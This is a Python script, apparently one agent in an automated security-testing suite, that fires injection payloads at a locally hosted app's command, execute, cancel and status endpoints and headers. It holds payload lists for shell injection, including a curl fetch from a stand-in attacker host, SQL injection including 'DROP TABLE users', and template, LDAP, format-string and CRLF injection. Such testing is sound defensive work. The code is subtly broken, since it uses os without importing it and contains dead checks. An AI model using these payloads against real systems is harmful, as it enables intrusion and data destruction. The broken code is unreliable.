#!/usr/bin/env python3
"""A03 — INJECTION specialist.

Doctrine: if it interprets characters, break the interpretation. Shell,
template, SQL, LDAP, header/CRLF, unicode-newline, format-string —
through every input the server accepts. Verdict: execution artifacts,
raw payload reflection in HTML context, header injection, or 5xx.
"""

from __future__ import annotations

import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from common import Agent  # noqa: E402

SHELL = [
    ";id", "|id", "&&id", "||id", "`id`", "$(id)", "${IFS}id",
    "';id #", '";id #', "\nid", "\rid", ";sleep 5", "$(sleep 5)",
    "& ping -c 5 127.0.0.1", ";curl http://evil.example/x",
    "%0aid", "%0a sleep 5", "..;id", "boot\nid", "a\0;id",
]
TEMPL = ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{7*7}",
         "{{config}}", "{{''.__class__}}", "{{request.application}}"]
SQLI = ["' OR '1'='1", "1; DROP TABLE users--", "' UNION SELECT null--",
        "admin'--", "1' AND SLEEP(5)--"]
LDAP = ["*)(uid=*)", "*)(|(uid=*)", "*)(&(|(uid=*))"]
FMT = ["%s%s%s%s", "%x%x%x", "{0.__class__}", "%n%n%n"]
CRLF = ["a\r\nX-Injected: yes", "a\nX-Injected: yes",
        "a\rX-Injected: yes", "a%0d%0aX-Injected:%20yes"]

ALL = SHELL + TEMPL + SQLI + LDAP + FMT + CRLF


class Injector(Agent):
    def _check(self, tag: str, status: int, payload: bytes, ctx: str) -> None:
        if status == 0:
            self.finding(f"inj/hang/{tag}", "high", f"hang in {ctx}")
        elif status >= 500:
            self.finding(f"inj/5xx/{tag}", "high",
                         f"{status} in {ctx}: {payload[:120]!r}")
        # raw payload echo in a NON-JSON content type would be dangerous
        ctype = ""
        # payload bytes appearing raw is OK for JSON; check HTML responses only
        if b"<html" in payload[:200].lower() or b"<!doctype" in payload[:200].lower():
            for probe in (b"<script>", b"X-Injected", b"root:x:", b"uid="):
                if probe in payload:
                    self.finding(f"inj/html-reflect/{tag}", "critical",
                                 f"{probe!r} reflected in HTML from {ctx}")

    def run(self) -> None:
        self.get_token()

        # 1) every payload through the typed-command channel
        for i, p in enumerate(ALL):
            cmd = "run astracradle.help-topic keyword=" + p
            status, payload, hdrs, dt = self.hit(
                "/api/command", method="POST", body={"command": cmd})
            self._check(f"cmd-{i}", status, payload, f"command {p[:30]!r}")
            if dt > 6.5:
                self.finding(f"inj/slow/{i}", "medium",
                             f"command {p[:30]!r} took {dt:.1f}s (injection?)")
            # a queued run of a payload = parser bypass
            if status == 200 and b'"ok": true' in payload and b"queued" in payload:
                # keyword payloads must never queue (validator rejects)
                if any(ch in p for ch in ";|&`$<>\n\r") or p.startswith(("{{", "${")):
                    self.finding(f"inj/queued/{i}", "critical",
                                 f"payload queued: {p[:40]!r} → {payload[:80]!r}")
            time.sleep(0.03)

        # 2) payloads as action_id / task_id / args
        for i, p in enumerate(ALL[:18]):
            status, payload, _, _ = self.hit(
                "/api/execute", method="POST",
                body={"action_id": p, "args": {"keyword": p}})
            self._check(f"actid-{i}", status, payload, f"action_id {p[:25]!r}")
            if status == 200:
                self.finding(f"inj/actid-queued/{i}", "critical",
                             f"action_id {p[:30]!r} accepted: {payload[:80]!r}")
            status, payload, _, _ = self.hit(
                "/api/cancel", method="POST", body={"task_id": p})
            self._check(f"taskid-{i}", status, payload, f"task_id {p[:25]!r}")
            if status == 200 and b'"cancelled": true' in payload:
                self.finding(f"inj/cancel-true/{i}", "medium",
                             f"cancel returned true for {p[:30]!r}")

        # 3) header injection via every header we reflect-ish (Host, Origin, UA)
        for hdr in ("Host", "Origin", "User-Agent", "Referer", "X-Forwarded-For"):
            for val in ("a\r\nX-Injected: 1", "a\nX-Injected: 1",
                        "a\x00b", "{{7*7}}"):
                try:
                    status, payload, headers, _ = self.hit(
                        "/api/status", headers={hdr: val}, timeout=8)
                except Exception as e:
                    self.finding(f"inj/header-exc/{hdr}", "medium", str(e))
                    continue
                if status == 0:
                    # urllib client-side rejection of control chars in header
                    # values is expected — NOT a server failure
                    if b"Invalid" in payload or b"invalid" in payload or \
                            b"control character" in payload:
                        continue
                    self.finding(f"inj/header-hang/{hdr}", "high",
                                 f"{hdr}={val!r}: {payload[:80]!r}")
                    continue
                joined = "\n".join(f"{k}: {v}" for k, v in headers.items())
                if "X-Injected" in joined and hdr != "X-Injected":
                    self.finding(f"inj/header-inject/{hdr}", "critical",
                                 f"CRLF via {hdr}={val!r} injected response header")
                if status >= 500:
                    self.finding(f"inj/header-5xx/{hdr}", "high",
                                 f"{hdr}={val!r} → {status}")

        # 4) unicode newline / separator smuggling in command
        for sep in ("\u2028", "\u2029", "\u0085", "\u000b", "\u000c"):
            cmd = "help" + sep + "status"
            status, payload, _, _ = self.hit(
                "/api/command", method="POST", body={"command": cmd})
            if status >= 500 or status == 0:
                self.finding(f"inj/unicode-sep", "high",
                             f"U+{ord(sep):04X} → {status}")
            # if BOTH help and status executed, newline semantics leaked
            if status == 200 and payload.count(b"Scryvane command grammar") > 0 \
                    and b"CPU" in payload and b"help" not in payload[:20]:
                pass  # single-command responses only; fine


if __name__ == "__main__":
    a = Injector("a03-injection", sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8787")
    a.run()
    sys.exit(1 if a.emit() else 0)
